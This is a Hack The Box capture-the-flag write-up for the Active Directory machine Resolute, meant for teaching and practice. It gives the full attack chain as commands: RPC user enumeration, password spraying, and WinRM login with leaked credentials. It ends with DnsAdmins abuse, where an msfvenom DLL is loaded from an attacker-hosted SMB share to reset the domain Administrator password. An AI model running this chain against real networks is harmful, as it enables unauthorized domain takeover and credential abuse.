---
description: >-
  Hack The Box Resolute writeup covering Active Directory enumeration,
  credential discovery, WinRM access, and DNSAdmins escalation.
icon: microsoft
---

# Resolute

{% embed url="https://app.hackthebox.com/machines/Resolute" %}

{% hint style="warning" %}
**Skills:**

* Active Directory reconnaissance
* RPC user enumeration and password spraying
* WinRM foothold
* Credential discovery with WinPEAS
* DNSAdmins privilege escalation
{% endhint %}

## Reconnaissance

### Workspace setup

Confirm connectivity to the target and create folders for scans, content, scripts, and exploits.

```bash
ping -c 1 10.129.96.155

mkdir {nmap,content,scripts,exploit}
```

<figure><img src="../../.gitbook/assets/image (2186).png" alt=""><figcaption></figcaption></figure>

### Full port scan

Scan every TCP port and save the results for later analysis.

```bash
nmap -p- --open -sS -Pn --min-rate 5000 -vvv 10.129.96.155 -oG allPorts
```

The scan identifies the following open ports:

> 53,88,135,139,389,445,464,593,636,3268,3269,5985,9389,47001,49664,49665,49666,49667,49671,49676,49677,49686,49711,50471

<figure><img src="../../.gitbook/assets/image (2187).png" alt=""><figcaption></figcaption></figure>

### Service and version scan

Enumerate the detected services and their versions.

```bash
nmap -sCV -p53,88,135,139,389,445,464,593,636,3268,3269,5985,9389,47001,49664,49665,49666,49667,49671,49676,49677,49686,49711,50471 10.129.96.155 -oN targered
```

<figure><img src="../../.gitbook/assets/image (2188).png" alt=""><figcaption></figcaption></figure>

### Add the target domain

Map `megabank.local` to the target IP address in `/etc/hosts`.

```bash
echo '10.129.96.155 megabank.local' >> /etc/hosts
```

### Enumerate domain users

Use anonymous RPC access to list domain users. Save the usernames for further testing.

```bash
rpcclient -U '' -N 10.129.96.155 -c 'enumdomusers'
rpcclient -U '' -N 10.129.96.155 -c 'enumdomusers' | awk -F'[][]' '/user:/ {print $2}' > users.txt
```

<figure><img src="../../.gitbook/assets/image (2189).png" alt=""><figcaption></figcaption></figure>

### Check for AS-REP roasting

No enumerated user account has Kerberos pre-authentication disabled.

```bash
GetNPUsers.py -usersfile users.txt -dc-ip "10.129.96.155" "megabank.local"/
```

<figure><img src="../../.gitbook/assets/image (2190).png" alt=""><figcaption></figcaption></figure>

### Review account descriptions

Query account descriptions through RPC to identify exposed credentials.

```bash
rpcclient -U '' -N 10.129.96.155 -c 'querydispinfo'
```

Marko's description reveals the password `Welcome123!`.

<figure><img src="../../.gitbook/assets/image (2191).png" alt=""><figcaption></figcaption></figure>

### Password spray the discovered credential

Test the discovered password against the enumerated accounts. It is valid for `melanie`.

```bash
nxc smb 10.129.96.155 -u users.txt -p passwords --continue-on-success
```

<figure><img src="../../.gitbook/assets/image (2192).png" alt=""><figcaption></figcaption></figure>

### Establish a WinRM session

The valid credentials provide remote access through WinRM.

```bash
nxc winrm 10.129.96.155 -u 'melanie' -p 'Welcome123!' 
evil-winrm -i 10.129.96.155 -u 'melanie' -p 'Welcome123!'
```

Retrieve the first flag from Melanie's profile.

<figure><img src="../../.gitbook/assets/image (2193).png" alt=""><figcaption></figcaption></figure>

## Privilege Escalation

### Collect BloodHound data

Collect Active Directory data as `melanie` and review possible escalation paths.

{% code overflow="wrap" %}
```bash
bloodhound-python -u 'melanie' -p 'Welcome123!' -d megabank.local -dc Resolute.megabank.local -ns 10.129.96.155 -c All --zip
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2194).png" alt=""><figcaption></figcaption></figure>

No direct escalation path appears for the current user. Run WinPEAS to enumerate the host.

{% code overflow="wrap" %}
```bash
.\winPEASx64.exe
```
{% endcode %}

WinPEAS identifies a PowerShell transcript log:

{% code overflow="wrap" %}
```bash
C:\PSTranscripts\20191203\PowerShell_transcript.RESOLUTE.OJuoBGhU.20191203063201.txt
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2195).png" alt=""><figcaption></figcaption></figure>

### Recover Ryan's credentials

The transcript exposes Ryan's credentials:

* username: ryan
* password: Serv3r4Admin4cc123!

<figure><img src="../../.gitbook/assets/image (2196).png" alt=""><figcaption></figcaption></figure>

Validate the recovered password against SMB.

{% code overflow="wrap" %}
```bash
nxc smb 10.129.96.155 -u ryan -p 'Serv3r4Admin4cc123!'
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2197).png" alt=""><figcaption></figcaption></figure>

### Review `note.txt`

The note explains that most system changes revert within one minute:

{% code overflow="wrap" %}
```bash
Email to team:

- due to change freeze, any system changes (apart from those to the administrator account) will be automatically reverted within 1 minute
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2198).png" alt=""><figcaption></figcaption></figure>

Ryan belongs to the `DnsAdmins` group.

<figure><img src="../../.gitbook/assets/image (2199).png" alt=""><figcaption></figcaption></figure>

### Abuse DnsAdmins membership

Generate a DLL payload that resets the domain Administrator password.

{% code overflow="wrap" %}
```bash
msfvenom -p windows/x64/exec cmd='net user administrator Password123! /domain' -f dll > da.dll
```
{% endcode %}

Start an SMB server to host the DLL.

{% code overflow="wrap" %}
```bash
impacket-smbserver -smb2support share ./
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2202).png" alt=""><figcaption></figcaption></figure>

Configure the DNS server to load the hosted plugin DLL.

{% code overflow="wrap" %}
```bash
dnscmd.exe Resolute.megabank.local /config /serverlevelplugindll \\10.10.15.2\share\da.dll
```
{% endcode %}

Restart the DNS service to load the configured plugin.

{% code overflow="wrap" %}
```bash
dnscmd Resolute.megabank.local /restart


sc.exe stop dns
sc.exe start dns
```
{% endcode %}

> Resolute.megabank.local completed successfully.\
> Command completed successfully.

<figure><img src="../../.gitbook/assets/image (2201).png" alt=""><figcaption></figcaption></figure>

### Validate Administrator access

The payload resets the Administrator password. Validate it, then connect through WinRM.

{% code overflow="wrap" %}
```bash
nxc smb 10.129.96.155 -u administrator -p 'Password123!'

evil-winrm -i 10.129.96.155 -u administrator -p 'Password123!'
```
{% endcode %}

Connect as Administrator and retrieve the root flag.

<figure><img src="../../.gitbook/assets/image (2203).png" alt=""><figcaption></figcaption></figure>
